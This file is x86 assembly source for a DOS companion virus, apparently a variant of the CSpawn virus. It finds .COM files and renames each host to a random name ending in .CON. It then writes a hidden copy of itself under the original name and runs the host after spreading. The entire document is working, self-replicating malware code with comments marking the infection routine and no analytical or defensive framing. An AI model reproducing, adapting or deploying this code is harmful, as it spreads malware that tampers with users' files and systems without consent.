.model tiny
.code
        org 100h
CSpawn:
        MOV SP, offset FINISH + 100h
        MOV AH, 4AH
        MOV BX,SP
        MOV CL,4
        SHR BX,CL ;shifting right by 4 positions means division by 16(as the number of paragraphs is needed)
        INC BX
        INT 21H

        MOV BX,2Ch
        MOV AX,[BX]
        MOV WORD PTR [PARAM_BLK],AX
        MOV AX,CS
        MOV WORD PTR [PARAM_BLK+4],AX
        MOV WORD PTR [PARAM_BLK+8],AX
        MOV WORD PTR [PARAM_BLK+12],AX

        MOV DX,offset REAL_NAME
        MOV BX,offset PARAM_BLK
        MOV AX,4B00h
        INT 21h

        CLI
	mov     bx,ax                   ;save return code here
        mov     ax,cs                   ;AX holds code segment
        mov     ss,ax                   ;restore stack first 
        mov     sp,(FINISH - CSpawn) + 200H
        sti                
	push    bx                
	mov     ds,ax                   ;Restore data segment
        mov     es,ax                   ;Restore extra segment
        mov     ah,1AH                  ;DOS set DTA function    
        mov     dx,80H                  ;put DTA at offset 80H      
        int     21H                
	call    FIND_FILES              ;Find and infect files
        pop     ax                      ;AL holds return value 
        mov     ah,4CH                  ;DOS terminate function     
	int     21H                     ;bye-bye

;The following routine searches for COM files and infects them

generate_random_number proc near

	; Save and restore cx
    push cx
    ; LCG algorithm: Xn+1 = (a * Xn + c) % m
	retry:
    mov ax, [seed]
    mov cx, 11021
	mov dx, 12345
    mul cx
    add ax, dx
    mov [seed], ax

    ; Return the result in DL
    mov dl, ah
	
	; Check if the result is between 65 and 122
    cmp dl, 65
    jl retry  ; Jump if less than 65
    cmp dl, 90
    jg retry  ; Jump if greater than 122
	
	; Restore cx
    pop cx
	

    ret
generate_random_number endp

FIND_FILES:
	mov ah,0
    int 1AH
	mov seed,dx	
	mov     dx,OFFSET COM_MASK      ;search for COM files
        mov     ah,4EH                  ;DOS find first file function 
        xor     cx,cx                   ;CX holds all file attributes
FIND_LOOP:      
	int     21H                
	jc      FIND_DONE               ;Exit if no files found
		push dx
		push bx
		push cx
		mov ah, 3Dh
		mov dx, 9Eh
		mov al, 0
		int 21h
		
		mov bx, ax
		mov ax,4202h
		xor cx, cx
		xor dx, DX
		int 21h
		
		mov cx, ax
		mov ah, 3Eh
		int 21h
		
		mov ax, cx
		
		
		pop cx
		pop bx
		pop dx
		
		cmp ax, 309
		je next
		
        call    INFECT_FILE             ;Infect the file!
	next:
        mov     ah,4FH                  ;DOS find next file function 
        jmp     FIND_LOOP               ;Try finding another file
FIND_DONE:      ret                     ;Return to caller
        COM_MASK        db      '*.COM',0               ;COM file search mask

;This routine infects the file specified in the DTA.

INFECT_FILE:                               
	mov     di,OFFSET REAL_NAME     ;DI points to new name
INF_GEN:
	
	push cx
	push dx
	mov cx, 8  ; Length of the random file name
	mov si, OFFSET buffer  ; Pointer to the buffer for the random file name
	label_loop:
		call generate_random_number
		
		; Store the ASCII character in the buffer
		mov [si], dl
		
		; Move to the next position in the buffer
		inc si
		
		; Decrease the counter
		loop label_loop
		
		; Append a dot
		mov byte ptr [si], '.'
	
		; Append ".con" as the file extension
		mov byte ptr [si + 1], 'C'
		mov byte ptr [si + 2], 'O'
		mov byte ptr [si + 3], 'N'
		
		; Null-terminate the string
		mov byte ptr [si+4], '$'
		
	pop dx	
	pop cx
	mov si, OFFSET buffer

INF_LOOP:	
	lodsb                           ;Load a character
	stosb                           ;and save it in buffer
	cmp      al, '$'                   ;Is it a $?
	jne     INF_LOOP                ;If so then leave the loop
	
	mov byte ptr[di-1], 0 ;change last character from $ to 0
	
	mov     dx,9EH                  ;DTA + 1EH
	mov     di,OFFSET REAL_NAME                
	mov     ah,56H                  ;rename original file
	int     21H
	jc      INF_EXIT                ;if can’t rename, already done

	mov     ah,3CH                  ;DOS create file function
        mov     cx,2                    ;set hidden attribute
        int     21H
        mov     bx,ax                   ;BX holds file handle
        mov     ah,40H                  ;DOS write to file function
        mov     cx,FINISH - CSpawn      ;CX holds virus length
        mov     dx,OFFSET CSpawn        ;DX points to CSpawn of virus
        int     21H                
	mov     ah,3EH                  ;DOS close file function
        int     21H
INF_EXIT:       ret
	REAL_NAME       db      13 dup (?)              ;Name of host to execute
	seed dw 0
	buffer db 13 dup(0)

	;DOS EXEC function parameter block
        PARAM_BLK       DW      ?                       ;environment segment
                	DD      80H                     ;@ of command line
	                DD      5CH                     ;@ of first FCB
        	        DD      6CH                     ;@ of second FCB
FINISH:
	end     CSpawn

